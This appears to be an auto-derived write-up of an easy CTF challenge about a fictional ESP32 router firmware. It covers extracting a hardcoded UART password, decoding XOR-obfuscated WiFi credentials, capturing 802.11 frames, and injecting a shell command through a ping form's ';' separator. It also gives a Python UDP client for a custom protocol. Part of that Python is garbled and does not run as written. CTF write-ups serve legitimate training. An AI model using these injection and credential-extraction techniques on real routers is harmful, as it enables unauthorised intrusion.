# Jnouned Router

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-54CE3B02EB8EDA9D`
> Repository: EspilonOrg/EspilonCTF-2026-Writeups
> Original path: ESP/Jnouner_Router/README.md
> Source: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/ESP/Jnouner_Router/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** easy

## Description

The CERT-CORP intercepted a strange firmware from an unknown router model built by the shady *JNouner Company*. Analysts found it targets an ESP32-based prototype, but the system is protected by a locked UART console. Flash the firmware, break into the system, and work your way through every layer of this device. Format: <REDACTED_FLAG>

## Concept

The CERT-CORP intercepted a strange firmware from an unknown router model built by the shady *JNouner Company*. Analysts found it targets an ESP32-based prototype, but the system is protected by a locked UART console. Flash the firmware, break into the system, and work your way through every layer of this device. Format: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Jnouned Router and recover the flag.

## Prerequisites

- — Flash the firmware Open the UART console:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Flag 1 — Console Access
- Flag 2 — 802.11 TX
- Flag 3 — Admin Panel (300 pts)
- Flag 4 — JMP Protocol (400 pts)

## Tools

curl, python, strings, wireshark, tshark, tcpdump, ghidra, git

## Phases

### flag_recovery: Flag 1 — Console Access

(100 pts) The UART console presents a jnoun-console> prompt requiring a password. Inspect admin.c in the firmware source (or run strings on the ELF) to find build_admin_password(). The password is assembled from three parts: Flag 1 is printed on success.

Documented artifact:
p1 = "jnoun-"
p2 = "admin-"
p3 = "2022"
→ password = <REDACTED_SECRET>"

**Expected:** admin_login jnoun-admin-2022

### flag_recovery: Flag 2 — 802.11 TX

(200 pts) From the admin console, read device settings: The output reveals WiFi credentials (XOR-obfuscated with key 0x37 in wifi.c): SSID: Jnoun-3E4C PSK: LAIN_H4v3_Ajnoun Trigger the 802.11 data-frame flood for 90 seconds: Put your WiFi adapter into monitor mode on the same channel and capture frames: Among the random noise frames, one frame emitted at a random time (5–85 seconds) contains Flag 2 as cleartext in its 802.11 data payload.

```bash
airmon-ng start wlan0
tcpdump -i wlan0mon -w capture.pcap
# or
tshark -i wlan0mon -w capture.pcap
```

**Expected:** settings
...
start_emitting

### flag_recovery: Flag 3 — Admin Panel (300 pts)

Connect to the WiFi AP (Jnoun-3E4C / LAIN_H4v3_Ajnoun). The router hosts an HTTP server at http://{target_ip}. Log in: admin / admin. The /admin page has a "ping" form posting to /api/ping. A hint on the page reads: "Parser séparateur ';'"* — the internal shell splits commands on ;. Inject via the target field: Decoded: target=x; flag Flag 3 prints to the UART console via ESP_LOGE.

```bash
curl -b "auth=1" -X POST http://{target_ip}/api/ping \
    -d "target=x%3B+flag"
```

### flag_recovery: Flag 4 — JMP Protocol (400 pts)

Trigger the exfiltration session via the web injection: The UART console leaks: The secret is JNOUNER_SECRET_EXFILTRATION. Authenticate with its SHA256 hash, then request all data blocks:

```python
import socket, struct, hashlib

HOST = "{target_ip}"
PORT = 6999
MAGIC = 0x4A4D5021
SECRET = b"JNOUNER_SECRET_EXFILTRATION"

secret_hash = hashlib.sha256(SECRET).digest()

# AUTH_REQUEST: magic(4) + type(1=0x01) + hash(32)
auth_pkt = struct.pack(">IB", MAGIC, 0x01) + secret_hash
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.sendto(auth_pkt, (HOST, PORT))

# AUTH_RESPONSE: magic(4) + type(1) + status(1) + token(4)
resp, _ = sock.recvfrom(1024)
magic, ptype, status, token = <REDACTED_SECRET>">IBBI", resp[:10])
print(f"Token: <REDACTED_SECRET>")

# Request all blocks
flag = b""
for block_id in range(10):
    # DATA_REQUEST: magic(4) + type(1=0x10) + token(4) + block_id(1)
    req = struct.pack(">IBIB", MAGIC, 0x10, token, block_id)
    sock.sendto(req, (HOST, PORT))
    resp, _ = sock.recvfrom(1024)

    # DATA_RESPONSE: magic(4)+type(1)+block_id(1)+total_blocks(1)+data_len(1)+data(N)+checksum(2)
    if len(resp) IBBBB", resp[:8])
    data = resp[8:8+dlen]
    flag += data
    if bid + 1 >= total:
        break

print(flag.decode())
```

**Expected:** target=x; start_session
...
JMP Server listening on UDP:6999
PROTOCOL INITIALIZATION LEAK:
  Magic: 0x4A4D5021
  Auth hash (SHA256): 
  Hint: Secret pattern is JNOUNER_SECRET_XXXX

## Source

- Repository: `EspilonOrg/EspilonCTF-2026-Writeups`
- Path: `ESP/Jnouner_Router/README.md`
- Commit: `23430d6c1e622139d47cd4e4a7b1ec588f711588`
- URL: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/ESP/Jnouner_Router/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
